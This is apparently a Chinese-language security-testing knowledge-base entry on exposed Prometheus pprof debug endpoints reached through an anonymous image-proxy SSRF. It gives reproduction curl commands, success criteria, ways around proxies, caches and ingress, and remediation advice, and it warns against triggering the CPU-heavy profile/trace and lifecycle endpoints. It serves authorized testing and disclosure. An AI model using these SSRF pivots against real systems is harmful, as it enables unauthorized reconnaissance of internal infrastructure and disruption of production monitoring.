# Prometheus web 端口 net/http/pprof 未鉴权（经图片代理 GET-SSRF）

## 1. 漏洞本质

Prometheus 二进制默认把 Go 标准库 `net/http/pprof` 注册在主 web 端口上，
**没有鉴权、也没有内置开关可关**（默认安装即开）。凡是能访问该端口的网络位置
（公网直连，或集群内任一 SSRF/代理），都能匿名读到：

| 端点 | 内容 | 敏感度 |
|---|---|---|
| `/debug/pprof/` | 索引页，列出全部 profile | 证明调试面开启 |
| `/debug/pprof/cmdline` | 完整启动命令行（配置文件路径、TSDB 路径、各种 flag） | 中：暴露部署结构与开关 |
| `/debug/pprof/goroutine?debug=1` | 全量协程栈（含内部包路径、scrape 循环、并发规模） | 中：代码实现与负载画像 |
| `/debug/pprof/heap` / `threadcreate` / `block` / `mutex` | 运行时快照 | 低-中 |
| `/debug/pprof/profile?seconds=30` / `/debug/pprof/trace` | 实时采样 | **高：消耗 CPU/内存/磁盘** |

攻击链：

```
公网匿名 → 可回显 GET-SSRF（/cdn/images/<任意hash>/?url=）
        → 集群内 prometheus.<cluster>.<env>.<brand>.pro
        → /debug/pprof/{,cmdline,goroutine?debug=1}
```

与同一实例的 `/api/v1/*` 未鉴权（另一条 KB）是**两个独立面**：
`/api/v1/*` 泄露的是 k8s 拓扑与抓取配置，pprof 泄露的是**进程自身**的启动参数与运行时栈，
若要走 `/api/v1/*` 被 WAF/网关拦掉，pprof 常常还开着。

## 2. 前置条件

- 目标 Prometheus web 端口可达（公网直连，或有一个「url 参数驱动、回显上游 2xx body」的匿名 GET-SSRF）；
- SSRF 出口能解析 `prometheus.<cluster>.<env>.<brand>.pro` 或直连 Pod IP:9090；
- 本机有系统代理时必须 `curl --noproxy '*'`；
- 每次换随机 hash，避开后端 `md5(url)` 缓存。

## 3. 复现步骤

```bash
H='https://<SSRF_HOST>'
P='/cdn/images/'"$(openssl rand -hex 8)"'/'      # hash 任意，防缓存
PROM='http://prometheus.<cluster>.<env>.<brand>.pro'

# ① 阴性对照：不带 url → 不出站
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H$P"
# => 404 (Image not found)

# ② pprof 索引页（判定调试面是否开启）
curl -sS --noproxy '*' -G --data-urlencode "url=$PROM/debug/pprof/" "$H$P"
# => 200 text/html, 2.2KB, <title>/debug/pprof/</title>

# ③ 启动参数 / 配置路径 / 生命周期开关
curl -sS --noproxy '*' -G --data-urlencode "url=$PROM/debug/pprof/cmdline" "$H$P"
# => 200 text/plain, 314B
#    /bin/prometheus --storage.tsdb.retention.time=7d --storage.tsdb.retention.size=100GB \
#      --config.file=/etc/config/prometheus.yml --storage.tsdb.path=/data --web.enable-lifecycle

# ④ 运行时协程栈
curl -sS --noproxy '*' -G --data-urlencode "url=$PROM/debug/pprof/goroutine?debug=1" "$H$P" -o goroutine.txt
# => 200, 38,168B, "goroutine profile: total 1848 ... prometheus/scrape.(*scrapeLoop).run ..."

# ⑤ 阳性对照（确认不是 CDN 缓存页）
curl -sS --noproxy '*' -G --data-urlencode "url=$PROM/-/ready" "$H$P"
# => 200 "Prometheus Server is Ready."
```

只读快照（可选，安全）：`heap` / `threadcreate` / `block` / `mutex`。

**不要随手触发**：`/debug/pprof/profile?seconds=30`、`/debug/pprof/trace`
会真实占用生产监控 CPU/内存并落盘，属资源耗尽面的实证，须授权明确允许。
`--web.enable-lifecycle` 存在时，`/-/reload` 与 `/-/quit` 会改动或停掉生产监控，
且 GET-only SSRF 无法 POST —— 一律不尝试，只在报告中记录"开关已开"。

## 4. 判据

| 条件 | 结论 |
|---|---|
| 不带 url → 404 | SSRF 对照成立，出站由 url 驱动 |
| `/debug/pprof/` → 200 + `<title>/debug/pprof/</title>` | pprof 调试面未鉴权，配置错误成立 |
| `/debug/pprof/cmdline` → 200 + `--config.file=` / `--storage.tsdb.path=` | 进程启动参数与部署路径泄露 |
| `/debug/pprof/goroutine?debug=1` → 200 + `goroutine profile: total N` | 运行时栈与内部代码路径泄露 |
| `/-/ready` → 200 Ready | 确认打到的就是 Prometheus 本身，不是反代错误页 |
| `cmdline` 含 `--web.enable-lifecycle` | 额外记录：管理生命周期接口开关被打开（但不可滥用） |

## 5. 失败常见原因

1. 系统代理劫持 → `--noproxy '*'`；
2. url 未编码，`&` 截断查询串 → `curl -G --data-urlencode`（`?debug=1` 同样）；
3. hash 命中 `md5(url)` 缓存 → 每次换随机 hash；
4. 前置 OAuth2 proxy / basic auth / 网关只放行 `/api/v1` → 401/403/登录页，别记成泄露；试 Pod IP:9090 绕 ingress；
5. prometheus-operator 前端剥掉了 pprof 路由 → 404，不代表主机上没开；
6. 只验证索引页就收工 → 必须补 cmdline/goroutine 才有可交付的泄露内容。

## 6. 影响与处置建议

- 影响：部署结构（配置文件位置、TSDB 路径、保留策略、生命周期开关）与内部实现细节外泄；
  可通过 profile/trace 对生产监控做低成本资源耗尽（本轮未触发）。
- 处置：在该实例前挂 basic auth（`--web.config.file`）或网关侧只放行 `/api/v1`、`/-/ready`；
  不要把 9090/pprof 直接暴露到集群内网任意可发 GET 的位置。
